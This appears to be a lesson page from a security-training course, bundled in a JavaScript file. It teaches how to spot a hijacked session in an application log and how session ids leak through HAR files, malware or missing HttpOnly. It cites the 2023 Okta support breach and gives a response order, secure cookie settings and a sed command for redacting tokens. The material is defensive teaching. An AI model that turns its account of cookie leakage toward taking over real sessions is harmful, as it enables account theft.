`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to recognise a stolen session in a log</li>
<li>Where session ids escape, although nothing was hacked</li>
<li>In which order you stop, repair and prove</li>
<li>How to write down such a case</li>
</ul>
<p>This is the last lab of the module. Everything in it you have seen before. The new thing is to use it together, with a real question: what has happened here?</p>
<h2 id="s-the-picture-of-a-stolen-session">The picture of a stolen session</h2>
<p>Somebody who guesses a password leaves many failed sign-ins. Somebody who steals a session leaves nothing of that kind. Look for these signs:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Sign</th>
<th>In this log</th>
</tr>
</thead>
<tbody><tr>
<td>The same session goes on at another address</td>
<td><code>event=new-address</code>, with <code>was=</code> and <code>ip=</code></td>
</tr>
<tr>
<td>Actions from an address that has never signed in</td>
<td><code>email-changed</code>, without a <code>login</code> before it</td>
</tr>
<tr>
<td>Another program in the middle of a session</td>
<td>The field <code>agent</code> changes</td>
</tr>
<tr>
<td>Activity after the sign-out</td>
<td>A line behind the <code>logout</code> of the same <code>session</code></td>
</tr>
</tbody></table></div>
<p>An alarm is only a question. Phones change their address when they leave the building. So compare three things: the time, the program, and what was done.</p>
<p>Useful commands:</p>
<pre><code>grep &#39;user=lily&#39; /var/log/bridge/app.log
grep &#39;ip=203.0.113.140&#39; /var/log/bridge/app.log
grep &#39;event=login&#39; /var/log/bridge/app.log | grep -c 203.0.113.140
</code></pre>
<p>The field <code>session</code> holds a hash. All lines with the same hash belong to one session.</p>
<h2 id="s-where-session-ids-escape">Where session ids escape</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Way</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>A recording for the support</td>
<td>A <strong>HAR file</strong></td>
</tr>
<tr>
<td>Malware on the computer</td>
<td>It copies the cookies of the browser</td>
</tr>
<tr>
<td>A foreign script</td>
<td>If <code>HttpOnly</code> is missing</td>
</tr>
<tr>
<td>Logs and addresses</td>
<td><code>?sid=...</code>, or a log with the whole <code>Cookie</code> header</td>
</tr>
</tbody></table></div>
<p><strong>HAR</strong> stands for <em>HTTP archive</em>. It is a JSON file with every request and every answer that the browser has seen. You make one in the panel <code>Network</code> of the DevTools, and support teams often ask for it. It is very useful, and it can hold everything: cookies, tokens, form fields with passwords.</p>
<p>This happened to a large company. In autumn 2023, attackers got into the support system of <strong>Okta</strong>, a provider for sign-ins. They read HAR files that customers had uploaded, and used the session tokens inside them to take over the sessions of five customers. Several of these customers noticed it themselves, from strange activity in their logs.</p>
<p>Since then, Chrome leaves out sensitive headers when it saves a HAR file, unless you ask for them. Do not rely on it. Look into the file before you send it.</p>
<h2 id="s-first-stop-then-repair">First stop, then repair</h2>
<p>The order matters:</p>
<ol>
<li><strong>Stop.</strong> End the sessions of the person on the server. This takes seconds.</li>
<li><strong>See what was done.</strong> Which data was read, which was changed? What did it open for him? A changed email address is a key to more: links for a new password go there.</li>
<li><strong>Repair the cause.</strong> Here: a sign-out that did not end the session, and no limits.</li>
<li><strong>Prove it.</strong> Repeat the attack. It must fail now.</li>
<li><strong>Clean up.</strong> Take the secrets out of all copies.</li>
<li><strong>Write it down</strong>, and tell the people whose data it was.</li>
</ol>
<p>The settings for step 3 stand in <code>/srv/bridge/settings.py</code>. All of them are from the labs before:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Value</th>
</tr>
</thead>
<tbody><tr>
<td><code>SESSION_DELETE_AT_LOGOUT</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td><code>SESSION_COOKIE_SAMESITE</code></td>
<td><code>&quot;Lax&quot;</code></td>
</tr>
<tr>
<td><code>SESSION_IDLE_SECONDS</code></td>
<td><code>1800</code></td>
</tr>
<tr>
<td><code>SESSION_MAX_SECONDS</code></td>
<td><code>28800</code></td>
</tr>
</tbody></table></div>
<h2 id="s-the-proxy-as-a-witness">The proxy as a witness</h2>
<p><strong>Sluice</strong> stands between the browser and the server, and writes down everything. You know it from the module &quot;HTTP in depth&quot;. Open it, and press <code>Connect Tidebrowser</code>. Then sign in. In the <code>History</code>, click the line <code>POST /login</code>, and read the header <code>Set-Cookie</code> of the answer. Compare it with the best line for a session cookie:</p>
<pre><code>Set-Cookie: __Host-id=...; Path=/; Secure; HttpOnly; SameSite=Lax
</code></pre>
<p>A proxy like this sees every session of the person who uses it. So its history is as secret as a HAR file.</p>
<h2 id="s-taking-a-secret-out-of-a-file">Taking a secret out of a file</h2>
<pre><code>sed -i &#39;s/bridge_sid=[0-9a-f]*/bridge_sid=REMOVED/g&#39; ~/evidence/lily-problem.har
</code></pre>
<p>The <code>g</code> at the end is important: all places, not only the first one in each line. Afterwards, look for the old value with <code>grep</code>. The HAR file of a real browser holds each cookie a second time, in a list called <code>cookies</code>, as <code>&quot;name&quot;: &quot;bridge_sid&quot;</code> and <code>&quot;value&quot;: &quot;...&quot;</code>. So search for the value itself, not only for <code>bridge_sid=</code>. In a real case, you first make a safe copy of the original evidence for those who investigate, in a place that only they can read.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://sec.okta.com/articles/2023/11/unauthorized-access-oktas-support-case-management-system-root-cause/" target="_blank" rel="noopener noreferrer">Okta: root cause of the breach of the support system, 2023</a></li>
<li><a href="https://attack.mitre.org/techniques/T1539/" target="_blank" rel="noopener noreferrer">Steal Web Session Cookie, MITRE ATT&amp;CK T1539</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61r3, Incident Response</a></li>
</ul>
`,module:"15-cookies"}]};export{o as default};
